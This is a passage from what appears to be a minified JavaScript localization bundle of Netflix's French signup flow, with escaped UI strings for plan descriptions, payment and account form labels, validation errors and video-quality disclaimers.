                    'Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Ajoutez\x20un\x20abonn\u00E9\x20suppl\u00E9mentaire\x20avec\x20l\x27offre\x20Standard\x20ou\x20jusqu\x27\u00E0\x20deux\x20abonn\u00E9s\x20suppl\u00E9mentaires\x20avec\x20l\x27offre\x20Premium.\x20\x3Ca\x20href\x3D"{learnMoreLink}"\x20target\x3D"_blank"\x3EEn\x20savoir\x20plus\x3C\x2Fa\x3E.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium\x20et\x20sur\x202\u00A0appareils\x20diff\u00E9rents\x20avec\x20les\x20offres\x20Standard\x20et\x20Standard\x20avec\x20pub.',
                  Rm4vHM:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium\x20et\x20sur\x202\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Standard.",
                  ZCOzDa:
                    'Si\x20vous\x20s\u00E9lectionnez\x20une\x20offre\x20avec\x20pub,\x20nous\x20vous\x20demanderons\x20de\x20fournir\x20votre\x20date\x20de\x20naissance\x20pour\x20personnaliser\x20les\x20publicit\u00E9s,\x20ainsi\x20qu\x27\u00E0\x20d\x27autres\x20fins\x20conformes\x20\u00E0\x20la\x20\x3Ca\x20href\x3D"{privacyStatementUrl}"\x20target\x3D"_blank"\x3ED\u00E9claration\x20de\x20confidentialit\u00E9\x3C\x2Fa\x3E\x20de\x20Netflix.',
                  rtEb4H: "T\u00E9l\u00E9chargements",
                  "2MyyeU": "Sans\x20pub",
                },
                "signup\x2Fsimplicity\x2FplanGrid": {
                  grid_title:
                    "Caract\u00E9ristiques\x20des\x20offres\x20Netflix",
                  plan_selector_title: "Offre",
                  plan_selector_description:
                    "S\u00E9lectionnez\x20l\x27offre\x20que\x20vous\x20souhaitez",
                  boolean_label:
                    "{hasFeature,\x20select,\x20true\x20{Oui}\x20other\x20{Non}}",
                },
                "signup\x2Fsimplicity\x2FverifyCard": {
                  label_cancel_without_verifying: "Retour",
                  label_verify_card_below:
                    "Veuillez\x20v\u00E9rifier\x20votre\x20carte\x20avec\x20votre\x20banque\x20ci-dessous.",
                  label_verify_card_below_nocharge:
                    "Veuillez\x20v\u00E9rifier\x20votre\x20carte\x20avec\x20votre\x20banque\x20ci-dessous.\x20Aucuns\x20frais\x20ne\x20vous\x20seront\x20factur\u00E9s.",
                  label_verify_later: "Un\x20souci\u00A0\x3F",
                  label_verify_later_link: "V\u00E9rifier\x20plus\x20tard",
                  label_you_will_not_be_charged:
                    "Aucuns\x20frais\x20ne\x20vous\x20seront\x20factur\u00E9s.",
                  title_pay_now: "V\u00E9rification\x20impossible\u00A0\x3F",
                  body_pay_now:
                    "Payez\x20{planPrice}\x20maintenant\x20pour\x20votre\x20premier\x20mois\x20et\x20v\u00E9rifiez\x20votre\x20carte\x20ult\u00E9rieurement.",
                  button_confirm_pay_now: "Payer\x20maintenant",
                  button_confirm_pay_now_add_card: "Ajouter\x20une\x20carte",
                  body_pay_now_add_card:
                    "Ajoutez\x20votre\x20carte\x20et\x20vous\x20proc\u00E9derez\x20\u00E0\x20sa\x20v\u00E9rification\x20ult\u00E9rieurement.",
                  body_pay_now_member_hold:
                    "Payez\x20{planPrice}\x20maintenant\x20pour\x20ce\x20mois-ci\x20et\x20v\u00E9rifiez\x20votre\x20carte\x20ult\u00E9rieurement.",
                },
                "signup\x2Fsimplicity\x2FformFields": {
                  label_creditCardNumber_20210517: "Num\u00E9ro\x20de\x20carte",
                  error_required_creditCardNumber_20210517:
                    "Veuillez\x20saisir\x20un\x20num\u00E9ro\x20de\x20carte.",
                  invalid_format_creditCardNumber_20210517:
                    "Veuillez\x20saisir\x20un\x20num\u00E9ro\x20de\x20carte\x20bancaire\x20valide.",
                  "gSRs\x2F4":
                    "Un\x20op\u00E9rateur\x20mobile\x20est\x20requis.",
                  "3En7bI": "Un\x20portefeuille\x20est\x20requis.",
                  label_name: "Nom",
                  wkRfY7: "Le\x20nom\x20est\x20obligatoire.",
                  gMIY91: "Veuillez\x20saisir\x20un\x20nom\x20valide.",
                  label_zipcode_20221110: "Code\x20postal",
                  error_required_creditZipcode_20210517:
                    "Veuillez\x20saisir\x20un\x20code\x20postal\x20de\x20facturation.",
                  "2qaHm1":
                    "Veuillez\x20saisir\x20un\x20code\x20postal\x20valide.",
                  label_customerIdentification_optional:
                    "CPF\x20\x28Facultatif\x29",
                  jfWA5L:
                    "Le\x20CPF\x20doit\x20comporter\x20entre\u00A0{minLength}\x20et\u00A0{maxLength}\x20caract\u00E8res.",
                  JFKdQ5:
                    "Le\x20CPF\x20doit\x20comporter\x20{length}\x20caract\u00E8res.",
                  label_allowCartesBancairesProcessing:
                    "Permettre\x20le\x20traitement\x20de\x20la\x20transaction\x20via\x20la\x20marque\u00A0CB\x20si\x20disponible",
                  label_code:
                    "Code\x20ou\x20PIN\x20de\x20la\x20carte\x20cadeau",
                  Kmjc8A:
                    "Le\x20code\x20ou\x20PIN\x20de\x20la\x20carte\x20cadeau\x20est\x20obligatoire.",
                  Jb1p4d:
                    "Le\x20code\x20ou\x20PIN\x20de\x20la\x20carte\x20cadeau\x20doit\x20comporter\x20{length}\x20caract\u00E8res.",
                  "2KMiAB":
                    "Veuillez\x20saisir\x20un\x20code\x20ou\x20PIN\x20de\x20carte\x20cadeau\x20valide.",
                  label_zipcode: "Code\x20postal",
                  "0eUJv\x2F": "Le\x20code\x20postal\x20est\x20obligatoire.",
                  invalid_length_zipcode_20210517:
                    "Veuillez\x20saisir\x20un\x20code\x20postal\x20valide.",
                  label_firstName_caseCorrected: "Pr\u00E9nom",
                  label_lastName_20210517: "Nom",
                  error_required_lastName_20210517:
                    "Veuillez\x20saisir\x20un\x20nom.",
                  error_required_firstName_20210517:
                    "Veuillez\x20saisir\x20un\x20pr\u00E9nom.",
                  uaM21z: "Veuillez\x20saisir\x20un\x20pr\u00E9nom\x20valide.",
                  "2abpL1": "Veuillez\x20saisir\x20un\x20nom\x20valide.",
                  label_deDebitPostalCode: "Code\x20postal",
                  HqRYf6: "La\x20ville\x20est\x20obligatoire.",
                  "\x2BA5C\x2F2":
                    "Veuillez\x20saisir\x20un\x20code\x20postal\x20valide.",
                  "4sxILe":
                    "La\x20rue\x20et\x20le\x20num\u00E9ro\x20sont\x20obligatoires.",
                  "8HS9Px": "La\x20ville\x20est\x20obligatoire.",
                  TPw0EK:
                    "La\x20ville\x20doit\x20comporter\x20entre\u00A0{minLength}\x20et\u00A0{maxLength}\x20caract\u00E8res.",
                  label_deDebitStreet: "Rue\x20et\x20N\u00B0",
                  label_deDebitCity: "Ville",
                  label_cvv_20221110: "Cryptogramme",
                  "zKNk\x2FJ": "Veuillez\x20saisir\x20un\x20cryptogramme.",
                  invalid_length_creditCardSecurityCode_20210517:
                    "Veuillez\x20saisir\x20un\x20cryptogramme\x20valide.",
                  label_expirationDate_20221109: "Date\x20d\x27expiration",
                  placeholder_expirationDate_20221110: "MM\x2FAA",
                  invalid_custom_error_creditExpirationMonth:
                    "La\x20date\x20d\x27expiration\x20entr\u00E9e\x20est\x20ant\u00E9rieure\x20\u00E0\x20aujourd\x27hui.",
                  error_required_expirationDate_20221107:
                    "Veuillez\x20saisir\x20une\x20date\x20d\x27expiration.",
                  "7bzBks":
                    "Le\x20mois\x20d\x27expiration\x20doit\x20\u00EAtre\x20compris\x20entre\u00A0{minValue}\x20et\u00A0{maxValue}.",
                  eqHmz8:
                    "L\x27ann\u00E9e\x20d\x27expiration\x20doit\x20\u00EAtre\x20comprise\x20entre\u00A0{minValue}\x20et\u00A0{maxValue}.",
                  label_allowChainingDebit_v2:
                    "En\x20cas\x20d\x27\u00E9chec\x20du\x20paiement\x20sous\x20forme\x20de\x20cr\u00E9dit,\x20autorisez\x20le\x20d\u00E9bit\x20si\x20l\x27option\x20est\x20disponible\x20avec\x20la\x20carte.",
                  label_cardProcessingType_CC: "Cr\u00E9dit",
                  label_cardProcessingType_DC: "D\u00E9bit",
                  label_allowChainingCredit_v2:
                    "En\x20cas\x20d\x27\u00E9chec\x20du\x20paiement\x20sous\x20forme\x20de\x20d\u00E9bit,\x20autorisez\x20le\x20cr\u00E9dit,\x20si\x20l\x27option\x20est\x20disponible\x20avec\x20la\x20carte.",
                  error_required_upiId:
                    "Veuillez\x20saisir\x20un\x20ID\u00A0UPI\x20valide.",
                  label_deDebitAccountNumber: "IBAN",
                  "dSb\x2FOs": "L\x27IBAN\x20est\x20obligatoire.",
                  Cizruf:
                    "L\x27IBAN\x20doit\x20comporter\x20entre\u00A0{minLength}\x20et\u00A0{maxLength}\x20caract\u00E8res.",
                  label_mobileNumber_v2: "Num\u00E9ro\x20de\x20mobile",
                  FGSjme:
                    "Un\x20num\u00E9ro\x20de\x20mobile\x20valide\x20est\x20obligatoire.",
                  invalid_format_phoneNumber:
                    "Veuillez\x20saisir\x20un\x20num\u00E9ro\x20de\x20mobile\x20valide.",
                  label_creditExpirationYear: "Ann\u00E9e\x20d\x27expiration",
                  label_debitCardNumber: "Num\u00E9ro\x20de\x20carte",
                  label_birthDate: "Date\x20de\x20naissance",
                  label_birthMonth: "Mois\x20de\x20naissance",
                  label_birthYear: "Ann\u00E9e\x20de\x20naissance",
                  label_debitCardExpirationYear:
                    "Ann\u00E9e\x20d\x27expiration",
                  label_postPaidMobileNumber:
                    "Num\u00E9ro\x20de\x20mobile\x20postpay\u00E9",
                  label_upiId: "ID\u00A0UPI",
                  label_bankChoice: "Choisir\x20une\x20banque",
                  label_deDebitBirthDate: "Date\x20de\x20naissance",
                  label_deDebitBirthMonth: "Mois\x20de\x20naissance",
                  label_deDebitBirthYear: "Ann\u00E9e\x20de\x20naissance",
                  "68XX1l":
                    "Vous\x20devez\x20indiquer\x20le\x20type\x20de\x20paiement.",
                  label_newBillingDay: "Jour",
                  rRGFfS:
                    "La\x20date\x20de\x20naissance\x20est\x20obligatoire.",
                  pQkHNI:
                    "Le\x20mois\x20de\x20naissance\x20est\x20obligatoire.",
                  ZxideB:
                    "L\x27ann\u00E9e\x20de\x20naissance\x20est\x20obligatoire.",
                  tXVsxs:
                    "Le\x20num\u00E9ro\x20de\x20carte\x20doit\x20comporter\x20entre\u00A0{minLength}\x20et\u00A0{maxLength}\x20caract\u00E8res.",
                  jEBk1z:
                    "Le\x20num\u00E9ro\x20de\x20carte\x20doit\x20comporter\u00A0{length}\x20caract\u00E8res.",
                  invalid_length_creditCardNumber_20210517:
                    "Veuillez\x20saisir\x20un\x20num\u00E9ro\x20de\x20carte\x20bancaire\x20valide.",
                  invalid_format_creditCardSecurityCode_20210517:
                    "Veuillez\x20saisir\x20un\x20cryptogramme\x20valide.",
                  "Zn2\x2B6\x2B":
                    "La\x20date\x20de\x20naissance\x20doit\x20\u00EAtre\x20comprise\x20entre\u00A0{minValue}\x20et\u00A0{maxValue}.",
                  "8QnGAO":
                    "Veuillez\x20saisir\x20une\x20date\x20de\x20naissance\x20valide.",
                  "Ds\x2FdcL":
                    "Le\x20mois\x20de\x20naissance\x20doit\x20\u00EAtre\x20compris\x20entre\u00A0{minValue}\x20et\u00A0{maxValue}.",
                  O3L2dI:
                    "Veuillez\x20saisir\x20un\x20mois\x20de\x20naissance\x20valide.",
                  Cu7Cnd:
                    "L\x27ann\u00E9e\x20de\x20naissance\x20doit\x20\u00EAtre\x20comprise\x20entre\u00A0{minValue}\x20et\u00A0{maxValue}.",
                  "a\x2BPiww":
                    "Veuillez\x20saisir\x20une\x20ann\u00E9e\x20de\x20naissance\x20valide.",
                  invalid_format_creditExpirationMonth_20210517:
                    "Veuillez\x20saisir\x20un\x20mois\x20d\x27expiration\x20valide.",
                  invalid_custom_error_creditExpirationYear:
                    "La\x20date\x20d\x27expiration\x20entr\u00E9e\x20est\x20ant\u00E9rieure\x20\u00E0\x20aujourd\x27hui.",
                  invalid_format_creditExpirationYear_20210517:
                    "Veuillez\x20saisir\x20une\x20ann\u00E9e\x20d\x27expiration\x20valide.",
                  error_required_debitCardNumber_20210517:
                    "Veuillez\x20saisir\x20un\x20num\u00E9ro\x20de\x20carte.",
                  invalid_format_debitCardNumber_20210517:
                    "Veuillez\x20saisir\x20un\x20num\u00E9ro\x20de\x20carte\x20bancaire\x20valide.",
                  invalid_length_debitCardNumber_20210517:
                    "Veuillez\x20saisir\x20un\x20num\u00E9ro\x20de\x20carte\x20bancaire\x20valide.",
                  invalid_custom_error_debitCardExpirationMonth:
                    "La\x20date\x20d\x27expiration\x20entr\u00E9e\x20est\x20ant\u00E9rieure\x20\u00E0\x20aujourd\x27hui.",
                  invalid_custom_error_debitCardExpirationYear:
                    "La\x20date\x20d\x27expiration\x20entr\u00E9e\x20est\x20ant\u00E9rieure\x20\u00E0\x20aujourd\x27hui.",
                  aoogr9:
                    "Le\x20code\x20ou\x20PIN\x20de\x20la\x20carte\x20cadeau\x20doit\x20comporter\x20entre\u00A0{minLength}\x20et\u00A0{maxLength}\x20caract\u00E8res.",
                  error_required_smsCode: "Le\x20code\x20est\x20obligatoire.",
                  invalid_length_smsCode: "Code\x20incorrect.",
                  invalid_format_smsCode: "Code\x20incorrect.",
                  invalid_length_phoneNumber:
                    "Veuillez\x20saisir\x20un\x20num\u00E9ro\x20de\x20mobile\x20valide.",
                  "3Sunth":
                    "L\x27IBAN\x20doit\x20comporter\x20{length}\x20caract\u00E8res.",
                  ZwXlQT:
                    "La\x20rue\x20et\x20le\x20num\u00E9ro\x20doivent\x20comporter\x20entre\u00A0{minLength}\x20et\u00A0{maxLength}\x20caract\u00E8res.",
                  jtcwz0:
                    "La\x20rue\x20et\x20le\x20num\u00E9ro\x20doivent\x20comporter\x20{length}\x20caract\u00E8res.",
                  "506hym":
                    "La\x20ville\x20doit\x20comporter\u00A0{length}\x20caract\u00E8res.",
                  "fd\x2FobB":
                    "Le\x20choix\x20de\x20banque\x20est\x20obligatoire.",
                  helper_learnMore:
                    '\x3Ca\x20href\x3D"{LEARN_MORE_URL}"\x3EEn\x20savoir\x20plus\x3C\x2Fa\x3E',
                  label_email: "E-mail",
                  label_password: "Mot\x20de\x20passe",
                  label_add_password: "Ajouter\x20un\x20mot\x20de\x20passe",
                  label_new_email: "Nouvelle\x20adresse\x20e-mail",
                  label_new_password: "Nouveau\x20mot\x20de\x20passe",
                  fkXIQC: "L\x27adresse\x20e-mail\x20est\x20obligatoire.",
                  wRfFd2:
                    "Veuillez\x20saisir\x20une\x20adresse\x20e-mail\x20valide.",
                  "F\x2B1NOx":
                    "L\x27adresse\x20e-mail\x20doit\x20comporter\x20entre\u00A0{minLength}\x20et\u00A0{maxLength}\x20caract\u00E8res.",
                  VGrwob: "Le\x20mot\x20de\x20passe\x20est\x20obligatoire.",
                  YsQMju:
                    "Le\x20mot\x20de\x20passe\x20ne\x20doit\x20pas\x20contenir\x20de\x20tilde\x20\x28\x7E\x29.",
                  YZGcq7:
                    "Le\x20mot\x20de\x20passe\x20doit\x20comporter\x20entre\u00A0{minLength}\x20et\u00A0{maxLength}\x20caract\u00E8res.",
                  invalid_custom_error_password:
                    "Veuillez\x20raccourcir\x20votre\x20mot\x20de\x20passe\x20\u00E0\x2060\u00A0caract\u00E8res\x20ou\x20moins.",
                  label_securityCode: "Cryptogramme\x20\x28CVV\x29",
                  h96UZs: "Le\x20cryptogramme\x20est\x20obligatoire.",
                  "4xbrP5":
                    "Veuillez\x20saisir\x20un\x20cryptogramme\x20valide.",
                  label_otpPhone: "Num\u00E9ro\x20de\x20mobile",
                  error_required_signupOtpCode:
                    "Le\x20code\x20est\x20obligatoire.",
                  invalid_length_signupOtpCode: "Code\x20incorrect.",
                  invalid_format_signupOtpCode: "Code\x20incorrect.",
                  "\x2BsTNXI":
                    "L\x27adresse\x20e-mail\x20ou\x20le\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone\x20doivent\x20comporter\x20entre\u00A0{minLength}\x20et\u00A0{maxLength}\x20caract\u00E8res.",
                  qPiDwd:
                    "Un\x20e-mail\x20ou\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone\x20est\x20obligatoire.",
                  JVsnn2:
                    "Veuillez\x20saisir\x20une\x20adresse\x20e-mail\x20ou\x20un\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone\x20valide.",
                  error_required_email_20210517:
                    "Veuillez\x20saisir\x20une\x20adresse\x20e-mail.",
                  error_required_password_20210517:
                    "Veuillez\x20saisir\x20un\x20mot\x20de\x20passe.",
                },
                "signup\x2Fpricetiering": {
                  text_1_stream_name: "Essentiel",
                  text_2_stream_name: "Standard",
                  text_4_stream_name: "Premium",
                  text_ultra_name: "Ultra",
                  text_disclaimer_vat:
                    'En\x20raison\x20d\x27une\x20baisse\x20temporaire\x20de\x20taxe,\x20votre\x20tarif\x20mensuel\x20va\x20diminuer.\x20Une\x20fois\x20le\x20montant\x20de\x20la\x20taxe\x20revenu\x20\u00E0\x20la\x20normale,\x20votre\x20tarif\x20habituel\x20sera\x20appliqu\u00E9.\x20Vous\x20trouverez\x20plus\x20d\x27informations\x20sur\x20les\x20prix\x20\x3Ca\x20href\x3D"{VAT_HELP_CENTER_URL}"\x20target\x3D"_blank"\x3Eici\x3C\x2Fa\x3E.',
                  text_disclaimer:
                    'La\x20disponibilit\u00E9\x20de\x20la\x20HD\x20et\x20de\x20l\x27Ultra\u00A0HD\x20d\u00E9pend\x20de\x20votre\x20FAI\x20et\x20des\x20capacit\u00E9s\x20de\x20l\x27appareil.\x20Les\x20contenus\x20ne\x20sont\x20pas\x20tous\x20disponibles\x20en\x20HD\x20ou\x20Ultra\x20HD.\x20Pour\x20en\x20savoir\x20plus,\x20veuillez\x20consulter\x20les\x20\x3Ca\x20href\x3D"\x2Ftermsofuse"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E.',
                  text_disclaimer_partner_package:
                    "\x2A\x20Le\x20montant\x20r\u00E9el\x20sera\x20peut-\u00EAtre\x20inf\u00E9rieur,\x20car\x20il\x20d\u00E9pend\x20de\x20l\x27offre\x20{PARTNER},\x20et\x20sera\x20refl\u00E9t\u00E9\x20sur\x20votre\x20facture\x20{PARTNER}.",
                  text_disclaimer_with_isp:
                    'La\x20disponibilit\u00E9\x20de\x20la\x20HD\x20et\x20de\x20l\x27Ultra\u00A0HD\x20d\u00E9pend\x20de\x20votre\x20FAI\x20et\x20des\x20capacit\u00E9s\x20de\x20l\x27appareil.\x20Les\x20contenus\x20ne\x20sont\x20pas\x20tous\x20disponibles\x20en\x20HD\x20ou\x20Ultra\u00A0HD.\x20Pour\x20en\x20savoir\x20plus,\x20veuillez\x20consulter\x20les\x20\x3Ca\x20href\x3D"\x2Ftermsofuse"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E.\x20Des\x20frais\x20de\x20FAI\x20et\x20de\x20transfert\x20de\x20donn\u00E9es\x20peuvent\x20s\x27appliquer.\x20Appareil\x20compatible\x20requis.',
                  text_disclaimer_with_hdr:
                    'La\x20disponibilit\u00E9\x20de\x20la\x20HD,\x20de\x20l\x27Ultra\u00A0HD\x20et\x20du\x20HDR\x20d\u00E9pend\x20de\x20votre\x20FAI\x20et\x20des\x20capacit\u00E9s\x20de\x20l\x27appareil.\x20Tous\x20les\x20contenus\x20ne\x20sont\x20pas\x20disponibles\x20dans\x20tous\x20les\x20formats.\x20Pour\x20en\x20savoir\x20plus,\x20veuillez\x20consulter\x20les\x20\x3Ca\x20href\x3D"\x2Ftermsofuse"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E.',
                  text_disclaimer_with_hdr_with_isp:
                    'La\x20disponibilit\u00E9\x20de\x20la\x20HD,\x20de\x20l\x27Ultra\u00A0HD\x20et\x20du\x20HDR\x20d\u00E9pend\x20de\x20votre\x20FAI\x20et\x20des\x20capacit\u00E9s\x20de\x20l\x27appareil.\x20Tous\x20les\x20contenus\x20ne\x20sont\x20pas\x20disponibles\x20dans\x20tous\x20les\x20formats.\x20Pour\x20en\x20savoir\x20plus,\x20veuillez\x20consulter\x20les\x20\x3Ca\x20href\x3D"\x2Ftermsofuse"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E.\x20Des\x20frais\x20de\x20FAI\x20et\x20de\x20transfert\x20de\x20donn\u00E9es\x20peuvent\x20s\x27appliquer.\x20Appareil\x20compatible\x20requis.',
                  text_disclaimer_quality_audio:
                    'La\x20disponibilit\u00E9\x20de\x20la\x20HD,\x20de\x20l\x27Ultra\u00A0HD\x20et\x20de\x20la\x20meilleure\x20qualit\u00E9\x20audio\x20d\u00E9pend\x20de\x20votre\x20FAI\x20et\x20des\x20capacit\u00E9s\x20de\x20l\x27appareil.\x20Tous\x20les\x20contenus\x20ne\x20sont\x20pas\x20disponibles\x20dans\x20tous\x20les\x20formats.\x20Pour\x20en\x20savoir\x20plus,\x20veuillez\x20consulter\x20les\x20\x3Ca\x20href\x3D"\x2Ftermsofuse"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E.',
                  text_disclaimer_with_isp_quality_audio:
                    'La\x20disponibilit\u00E9\x20de\x20la\x20HD,\x20de\x20l\x27Ultra\u00A0HD\x20et\x20de\x20la\x20meilleure\x20qualit\u00E9\x20audio\x20d\u00E9pend\x20de\x20votre\x20FAI\x20et\x20des\x20capacit\u00E9s\x20de\x20l\x27appareil.\x20Tous\x20les\x20contenus\x20ne\x20sont\x20pas\x20disponibles\x20dans\x20tous\x20les\x20formats.\x20Pour\x20en\x20savoir\x20plus,\x20veuillez\x20consulter\x20les\x20\x3Ca\x20href\x3D"\x2Ftermsofuse"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E.\x20Des\x20frais\x20de\x20FAI\x20et\x20de\x20transfert\x20de\x20donn\u00E9es\x20peuvent\x20s\x27appliquer.\x20Appareil\x20compatible\x20requis.',
                  text_disclaimer_with_resolution_v2021Q2:
                    'La\x20disponibilit\u00E9\x20de\x20la\x20HD\x20\x28720p\x29,\x20de\x20la\x20Full\u00A0HD\x20\x281080p\x29,\x20de\x20l\x27Ultra\u00A0HD\x20\x284K\x29\x20et\x20de\x20la\x20HDR\x20d\u00E9pend\x20de\x20votre\x20connexion\x20Internet\x20et\x20des\x20capacit\u00E9s\x20de\x20l\x27appareil.\x20Tous\x20les\x20contenus\x20ne\x20sont\x20pas\x20disponibles\x20dans\x20toutes\x20les\x20r\u00E9solutions.\x20Pour\x20en\x20savoir\x20plus,\x20veuillez\x20consulter\x20nos\x20\x3Ca\x20href\x3D"https:\x2F\x2Fhelp.netflix.com\x2Flegal\x2Ftermsofuse"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E.',
                  text_disclaimer_with_resolution_with_isp_v2021Q2:
                    'La\x20disponibilit\u00E9\x20de\x20la\x20HD\x20\x28720p\x29,\x20de\x20la\x20Full\u00A0HD\x20\x281080p\x29,\x20de\x20l\x27Ultra\u00A0HD\x20\x284K\x29\x20et\x20de\x20la\x20HDR\x20d\u00E9pend\x20de\x20votre\x20connexion\x20Internet\x20et\x20des\x20capacit\u00E9s\x20de\x20l\x27appareil.\x20Tous\x20les\x20contenus\x20ne\x20sont\x20pas\x20disponibles\x20dans\x20toutes\x20les\x20r\u00E9solutions.\x20Des\x20frais\x20de\x20FAI\x20et\x20de\x20transfert\x20de\x20donn\u00E9es\x20peuvent\x20s\x27appliquer.\x20Pour\x20en\x20savoir\x20plus,\x20veuillez\x20consulter\x20nos\x20\x3Ca\x20href\x3D"https:\x2F\x2Fhelp.netflix.com\x2Flegal\x2Ftermsofuse"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E.',
                  text_disclaimer_with_resolution_without_720p:
                    'La\x20disponibilit\u00E9\x20de\x20la\x20Full\u00A0HD\x20\x281080p\x29,\x20de\x20l\x27Ultra\u00A0HD\x20\x284K\x29\x20et\x20de\x20la\x20HDR\x20d\u00E9pend\x20de\x20votre\x20connexion\x20Internet\x20et\x20des\x20capacit\u00E9s\x20de\x20l\x27appareil.\x20Les\x20contenus\x20ne\x20sont\x20pas\x20tous\x20disponibles\x20en\x20HD,\x20Full\u00A0HD,\x20Ultra\u00A0HD\x20ou\x20HDR.\x20Pour\x20en\x20savoir\x20plus,\x20veuillez\x20consulter\x20les\x20\x3Ca\x20href\x3D"\x2Ftermsofuse"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E.',
                  text_disclaimer_with_resolution_with_isp_without_720p:
                    'La\x20disponibilit\u00E9\x20de\x20la\x20HD\x20\x28720p\x29,\x20de\x20la\x20Full\u00A0HD\x20\x281080p\x29,\x20de\x20l\x27Ultra\u00A0HD\x20\x284K\x29\x20et\x20de\x20la\x20HDR\x20d\u00E9pend\x20de\x20votre\x20connexion\x20Internet\x20et\x20des\x20capacit\u00E9s\x20de\x20l\x27appareil.\x20Les\x20contenus\x20ne\x20sont\x20pas\x20tous\x20disponibles\x20en\x20HD,\x20Full\u00A0HD,\x20Ultra\u00A0HD\x20ou\x20HDR.\x20Pour\x20en\x20savoir\x20plus,\x20veuillez\x20consulter\x20les\x20\x3Ca\x20href\x3D"\x2Ftermsofuse"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E.\x20Des\x20frais\x20de\x20FAI\x20et\x20de\x20transfert\x20de\x20donn\u00E9es\x20peuvent\x20s\x27appliquer.\x20Appareil\x20compatible\x20requis.',
                  EOYvPz:
                    'La\x20disponibilit\u00E9\x20de\x20la\x20Full\u00A0HD\x20\x281080p\x29,\x20de\x20l\x27Ultra\u00A0HD\x20\x284K\x29\x20et\x20de\x20la\x20HDR\x20d\u00E9pend\x20de\x20votre\x20connexion\x20Internet\x20et\x20des\x20capacit\u00E9s\x20de\x20l\x27appareil.\x20Tous\x20les\x20contenus\x20ne\x20sont\x20pas\x20disponibles\x20dans\x20toutes\x20les\x20r\u00E9solutions.\x20Pour\x20en\x20savoir\x20plus,\x20veuillez\x20consulter\x20les\x20\x3Ca\x20href\x3D"https:\x2F\x2Fhelp.netflix.com\x2Flegal\x2Ftermsofuse"\x20target\x3D"_blank"\x3EConditions\x20d\x27utilisation\x3C\x2Fa\x3E.',
                  text_disclaimer_people_msbp_v3:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20les\x20offres\x20Essentiel\x20et\x20Mobile.",
                  text_disclaimer_people_bsp_v3:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20l\x27offre\x20Essentiel.",
                  text_disclaimer_people_msbp_v2021Q2:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20les\x20offres\x20Essentiel\x20et\x20Mobile.",
                  text_disclaimer_people_bsp_v2021Q2:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20l\x27offre\x20Essentiel.",
                  text_disclaimer_people_dbt_mmsbp:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20les\x20offres\x20Mobile\x2B\x20et\x20Mobile.",
                  text_disclaimer_people_dbt_msbp:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20l\x27offre\x20Mobile\x2B.",
                  text_disclaimer_people_dbt_all:
